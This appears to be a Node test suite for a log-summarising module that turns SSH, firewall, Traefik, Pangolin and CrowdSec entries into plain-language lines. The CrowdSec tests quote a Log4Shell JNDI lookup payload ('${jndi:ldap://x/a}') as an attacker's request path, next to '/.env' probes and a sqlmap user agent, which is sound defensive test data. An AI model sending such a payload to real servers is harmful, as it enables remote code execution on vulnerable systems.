// Tests for web/static/plainlog.js: node --test web/
"use strict";
const test = require("node:test");
const assert = require("node:assert/strict");
const P = require("./static/plainlog.js");

const one = (name, line) => P.parse(name, line);
const groups = (name, lines) => P.group(lines.map((l) => P.parse(name, l)));

test("sshd: failed, accepted, gave up", () => {
  let it = one("sshd", "2026-12-18T07:15:01.280978+00:00 mail sshd[4120]: Failed password for invalid user admin from 203.0.113.5 port 51234 ssh2");
  assert.equal(it.mark, "bad");
  assert.equal(it.ip, "203.0.113.5");
  assert.equal(it.text, 'wrong password, unknown user "admin"');
  assert.equal(it.t, Date.parse("2026-12-18T07:15:01Z") / 1000);
  it = one("sshd", "2026-12-18T07:16:40+00:00 mail sshd-session[4188]: Accepted publickey for root from 198.51.100.7 port 40022 ssh2: ED25519 SHA256:abc");
  assert.deepEqual([it.mark, it.ip, it.text], ["good", "198.51.100.7", "root logged in with a key"]);
  it = one("sshd", "2026-12-18T07:16:52+00:00 mail sshd[4190]: Connection closed by authenticating user root 203.0.113.5 port 51300 [preauth]");
  assert.equal(it.text, "gave up before logging in (root)");
  it = one("sshd", "Dec 18 07:15:01 mail sshd[1]: Invalid user test from 203.0.113.8 port 22");
  assert.deepEqual([it.mark, it.ip, it.text], ["bad", "203.0.113.8", 'unknown user "test"']);
});

test("sshd log: a cron task's two lines become one; unknown programs stay as they are", () => {
  const g = groups("sshd", [
    "2026-12-18T07:15:01.280978+00:00 mail CRON[1895358]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)",
    "2026-12-18T07:15:01.287320+00:00 mail CRON[1895358]: pam_unix(cron:session): session closed for user root",
    "2026-12-18T07:17:01.293799+00:00 mail CRON[1895885]: pam_unix(cron:session): session opened for user root(uid=0) by root(uid=0)",
  ]);
  assert.equal(g.length, 2);
  assert.deepEqual([g[0].text, g[0].n, g[0].lines], ["task ran as root", 2, [0, 1]]);
  const it = one("sshd", "2026-12-18T07:20:00+00:00 mail postfix/smtpd[12]: connect from unknown[203.0.113.9]");
  assert.deepEqual([it.parsed, it.tag, it.text], [false, "postfix/smtpd", "connect from unknown[203.0.113.9]"]);
});

const ufwLine = (rest) => "2026-12-13T22:02:29.133466+00:00 mail kernel: [UFW BLOCK] IN=eth0 OUT= MAC=00:00:00:00:00:00:00:00:00:00:00:00:08:00 " + rest;

test("ufw: new connection, late packet, late reply, repeats", () => {
  let it = one("ufw", ufwLine("SRC=203.0.113.9 DST=192.0.2.1 LEN=44 TOS=0x00 PREC=0x00 TTL=240 ID=1 PROTO=TCP SPT=40000 DPT=3389 WINDOW=1024 RES=0x00 SYN URGP=0 "));
  assert.deepEqual([it.mark, it.ip, it.text], ["block", "203.0.113.9", "blocked → 3389/tcp (Remote Desktop), new connection on eth0"]);
  it = one("ufw", ufwLine("SRC=192.0.2.248 DST=192.0.2.2 LEN=80 TOS=0x00 PREC=0x00 TTL=63 ID=6877 DF PROTO=TCP SPT=32400 DPT=57394 WINDOW=66 RES=0x00 ACK PSH URGP=0 "));
  assert.equal(it.mark, "info");
  assert.match(it.text, /late packet from port 32400 to 57394\/tcp, not a new connection/);
  it = one("ufw", ufwLine("SRC=198.51.100.2 DST=192.0.2.1 LEN=92 TOS=0x00 PREC=0x00 TTL=52 ID=18900 PROTO=UDP SPT=51820 DPT=52747 LEN=72 "));
  assert.match(it.text, /late reply from port 51820 \(WireGuard\) to 52747\/udp/);
  const same = ufwLine("SRC=203.0.113.9 DST=192.0.2.1 LEN=44 TTL=240 ID=1 PROTO=UDP SPT=40000 DPT=161 LEN=20 ");
  const g = groups("ufw", [same, same, same, same, same, same]);
  assert.deepEqual([g.length, g[0].n, g[0].text], [1, 6, "blocked → 161/udp (SNMP) on eth0"]);
});

const tr = (o) => JSON.stringify(Object.assign({ ClientHost: "198.51.100.7", DownstreamStatus: 200, Duration: 35775072,
  RequestHost: "media.example.com", RequestMethod: "GET", RequestPath: "/media/providers?includePreferences=1",
  RouterName: "2-Media-router@http", StartUTC: "2026-12-18T17:16:59.529883042Z", "request_User-Agent": "PlexMediaServer/1.41.8" }, o));

test("traefik: a request, secrets hidden, a closed websocket, the bare IP", () => {
  let it = one("traefik", tr({}));
  assert.deepEqual([it.tag, it.mark, it.ip], ["200", "good", "198.51.100.7"]);
  assert.equal(it.text, "GET media.example.com/media/providers?includePreferences=1 · 36 ms · PlexMediaServer");
  it = one("traefik", tr({ DownstreamStatus: 0, Duration: 14168741279, RequestPath: "/:/websockets/notifications?X-Plex-Token=bqENXSoiFPsJ&a=1" }));
  assert.equal(it.tag, "–");
  assert.equal(it.text, "GET media.example.com/:/websockets/notifications?X-Plex-Token=•••&a=1 · closed after 14 s · PlexMediaServer");
  it = one("traefik", tr({ DownstreamStatus: 404, RequestHost: "192.0.2.1", RequestPath: "/.env", RouterName: "", Duration: 900000,
    "request_User-Agent": "curl/8.4.0" }));
  assert.deepEqual([it.mark, it.text], ["flag", "GET /.env on the bare IP · 1 ms · curl"]);
  it = one("traefik", tr({ "request_User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36" }));
  assert.match(it.text, / · Chrome$/);
  it = one("traefik", '{"ClientHost":"198.51.1');
  assert.equal(it.parsed, false);
});

test("pangolin: restart burst, logins, site connector", () => {
  const g = groups("pangolin", [
    "2026-12-17T14:31:44+00:00 [\u001b[32minfo\u001b[39m]: Pangolin gathers anonymous usage data to help us",
    "2026-12-17T14:31:44+00:00 [\u001b[32minfo\u001b[39m]: Rebuild queue processor started",
    "2026-12-17T14:31:44+00:00 [\u001b[32minfo\u001b[39m]: Dashboard API server is running on http://localhost:3000",
    "2026-12-17T14:31:52+00:00 [\u001b[32minfo\u001b[39m]: Client added to tracking - NEWT ID: fm592unnbc, Connection ID: x, Total connections: 1, Config version: 0",
    "2026-12-17T14:31:52+00:00 [\u001b[32minfo\u001b[39m]: WebSocket connection fully established and ready - NEWT ID: fm592unnbc",
  ]);
  assert.equal(g.length, 2);
  assert.deepEqual([g[0].mark, g[0].text, g[0].n], ["restart", "started", 3]);
  assert.deepEqual([g[1].text, g[1].n], ["connector fm592unnbc connected (1 connected)", 2]);
  let it = one("pangolin", "2026-12-13T09:00:01.000Z [warn]: Username or password incorrect. Email: a@example.com. IP: 203.0.113.7.");
  assert.deepEqual([it.mark, it.ip, it.text], ["bad", "203.0.113.7", "wrong password for a@example.com"]);
  it = one("pangolin", "2026-12-13 09:00:01 [info]: Resource pincode incorrect. Resource ID: 4. IP: 2001:db8::9.");
  assert.deepEqual([it.ip, it.text], ["2001:db8::9", "wrong PIN for resource 4"]);
  it = one("pangolin", "garbage");
  assert.equal(it.parsed, false);
});

test("maskQuery leaves plain values alone", () => {
  assert.equal(P.maskQuery("/a?page=2&api_key=x&sort=up"), "/a?page=2&api_key=•••&sort=up");
  assert.equal(P.maskQuery("/no/query"), "/no/query");
});

test("sshd log: two-step codes, PAM errors, sudo -i, user sessions", () => {
  const T = "2026-12-17T17:07:13.383397+00:00 mail ";
  let it = one("sshd", T + "sshd(pam_google_authenticator)[1640030]: Invalid verification code for alice");
  assert.deepEqual([it.mark, it.tag, it.text], ["bad", "SSH", "wrong two-step code for alice"]);
  it = one("sshd", T + "sshd(pam_google_authenticator)[1640076]: Accepted google_authenticator for alice");
  assert.deepEqual([it.mark, it.text], ["good", "alice gave the right two-step code"]);
  it = one("sshd", T + "sshd[1640070]: error: PAM: Authentication failure for alice from 203.0.113.5");
  assert.deepEqual([it.mark, it.ip, it.text], ["bad", "203.0.113.5", "wrong password for alice"]);
  it = one("sshd", T + "sshd[1640070]: Postponed keyboard-interactive for alice from 203.0.113.5 port 5022 ssh2 [preauth]");
  assert.deepEqual([it.mark, it.text], ["info", "alice gave a password, asked for the next step"]);
  const g = groups("sshd", [
    T + "sudo[7]: pam_unix(sudo-i:session): session opened for user root(uid=0) by alice(uid=1000)",
    T + "sudo[7]: pam_unix(sudo-i:session): session closed for user root",
  ]);
  assert.deepEqual([g.length, g[0].tag, g[0].text, g[0].n], [1, "sudo", "alice became root", 2]);
  const u = groups("sshd", [
    T + "(systemd): pam_unix(systemd-user:session): session opened for user alice(uid=1000) by alice(uid=0)",
    T + "(sd-pam): pam_unix(systemd-user:session): session closed for user alice",
  ]);
  assert.deepEqual([u[0].parsed, u[0].text, u[1].text], [true, "user services started for alice", "user services stopped for alice"]);
});

test("pangolin: access not allowed", () => {
  const it = one("pangolin", "2026-12-17T14:40:00+00:00 [info]: Resource access not allowed. Resource ID: 3. IP: 203.0.113.7.");
  assert.deepEqual([it.mark, it.ip, it.text], ["flag", "203.0.113.7", "not let into resource 3"]);
  const said = (l, names) => P.parse("pangolin", "2026-12-17T14:40:00+00:00 [info]: " + l + " IP: 203.0.113.7.", names).text;
  assert.equal(said("Resource access not allowed. Resource ID: 3.", { 3: "My-Wiki" }), "not let into My-Wiki (resource 3)");
  assert.equal(said("Resource access not allowed. Resource ID: 3.", { 4: "Photos" }), "not let into resource 3");
  assert.equal(said("Resource pincode incorrect. Resource ID: 3.", { 3: "My-Wiki" }), "wrong PIN for My-Wiki (resource 3)");
});

test("sudo: a refused attempt is not shown as run", () => {
  const T = "2026-12-17T17:07:13+00:00 mail sudo[9]: ";
  for (const why of ["user NOT in sudoers", "3 incorrect password attempts", "command not allowed"]) {
    const it = one("sshd", T + `    bob : ${why} ; TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/id`);
    assert.deepEqual([it.mark, it.text], ["bad", `bob was refused running /bin/id as root (${why})`], why);
  }
  const ok = one("sshd", T + "    bob : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/bin/id");
  assert.deepEqual([ok.mark, ok.text], ["info", "bob ran as root: /bin/id"]);
});

test("pangolin: the address is the last IP:, not one typed into the email", () => {
  const it = one("pangolin", "2026-12-13T09:00:01Z [warn]: Username or password incorrect. Email: a. IP: 192.0.2.66. IP: 203.0.113.7.");
  assert.deepEqual([it.ip, it.text], ["203.0.113.7", "wrong password for a. IP: 192.0.2.66"]);
});

test("traefik: the address is ClientAddr's, not a forwarded-for ClientHost", () => {
  assert.equal(one("traefik", tr({ ClientAddr: "203.0.113.5:40000", ClientHost: "192.0.2.99" })).ip, "203.0.113.5");
  assert.equal(one("traefik", tr({ ClientAddr: "[2001:db8::7]:40000", ClientHost: "192.0.2.99" })).ip, "2001:db8::7");
  assert.equal(one("traefik", tr({ ClientAddr: "2001:db8::8", ClientHost: "192.0.2.99" })).ip, "2001:db8::8");
});

const cs = (o) => P.parse("crowdsec", JSON.stringify({ id: 4, time: "2026-12-29T21:23:07Z", ip: "203.0.113.10", scenario: "crowdsecurity/http-probing", kind: "crowdsec", events: 11, ...o }));

test("CrowdSec: what the address did, how often, and what CrowdSec decided", () => {
  let x = cs({ decision: "captcha", for: "4h", paths: ["/a", "/b", "/c", "/d", "/e"] });
  assert.equal(x.text, "looked for pages that don't exist · 11 requests: /a, /b, /c and more · http-probing");
  assert.deepEqual([x.tag, x.mark, x.ip, x.t, x.parsed], ["captcha 4h", "flag", "203.0.113.10", Date.parse("2026-12-29T21:23:07Z") / 1000, true]);
  x = cs({ scenario: "crowdsecurity/apache_log4j2_cve-2021-44228", events: 1, decision: "ban", for: "4h", paths: ["/?x=${jndi:ldap://x/a}"] });
  assert.equal(x.text, "tried a known hole, CVE-2021-44228 · 1 request: /?x=${jndi:ldap://x/a} · apache_log4j2_cve-2021-44228");
  assert.deepEqual([x.tag, x.mark], ["ban 4h", "block"]);
  x = cs({ scenario: "crowdsecurity/vpatch-env-access", kind: "waf", events: 1, site: "a.example.com", paths: ["/.env"] });
  assert.equal(x.text, "stopped by CrowdSec's web firewall · 1 request: a.example.com/.env · vpatch-env-access");
  assert.equal(x.tag, "blocked");
  x = cs({ scenario: "crowdsecurity/http-bad-user-agent", events: 2, agent: "sqlmap/1.7", paths: ["/"], decision: "captcha", for: "4h" });
  assert.equal(x.text, "used a scanner tool (sqlmap/1.7) · 2 requests: / · http-bad-user-agent");
});

test("CrowdSec: by hand, simulated, a login log and a scenario bouncer doesn't know", () => {
  let x = cs({ scenario: "by hand", kind: "cscli", events: 1, decision: "ban", for: "1h" });
  assert.deepEqual([x.text, x.tag], ["added by hand: by hand", "ban 1h"]);
  x = cs({ scenario: "crowdsecurity/ssh-bf", events: 6, decision: "ban", for: "4h", simulated: true });
  assert.deepEqual([x.text, x.tag, x.mark], ["guessed SSH passwords · 6 attempts · ssh-bf", "simulated", "info"]);
  assert.equal(cs({ scenario: "someone/new-thing", events: 3, decision: "ban", for: "4h" }).text, "someone/new-thing · 3 events");
  assert.equal(cs({ paths: ["/x?token=abc"], events: 1 }).text, "looked for pages that don't exist · 1 request: /x?token=••• · http-probing");
  assert.equal(P.parse("crowdsec", "{broken").parsed, false);
});

test("CrowdSec in Activity: the same words, from the event's detail", () => {
  assert.equal(P.crowdsecSays("http-probing, 11 events, captcha 4h: /a, /b"), "looked for pages that don't exist · 11 requests: /a, /b · captcha 4h");
  assert.equal(P.crowdsecSays("vpatch-env-access, 1 event, blocked: /.env"), "stopped by CrowdSec's web firewall · 1 request: /.env · blocked");
  assert.equal(P.crowdsecSays("by hand, 1 event, ban 1h"), "by hand · ban 1h");
  assert.equal(P.crowdsecSays("odd"), "odd");
  assert.equal(P.crowdsecSays("http-probing"), "looked for pages that don't exist");
});

test("Traefik: a log that leaves out the site doesn't say there was none", () => {
  const x = P.parse("traefik", '{"ClientAddr":"203.0.113.50:1","DownstreamStatus":200,"Duration":120000,"RequestMethod":"GET","RequestPath":"/","ServiceName":"1-service@http","StartUTC":"2026-12-29T21:00:00Z"}');
  assert.ok(x.text.startsWith("GET / · "), x.text);
});
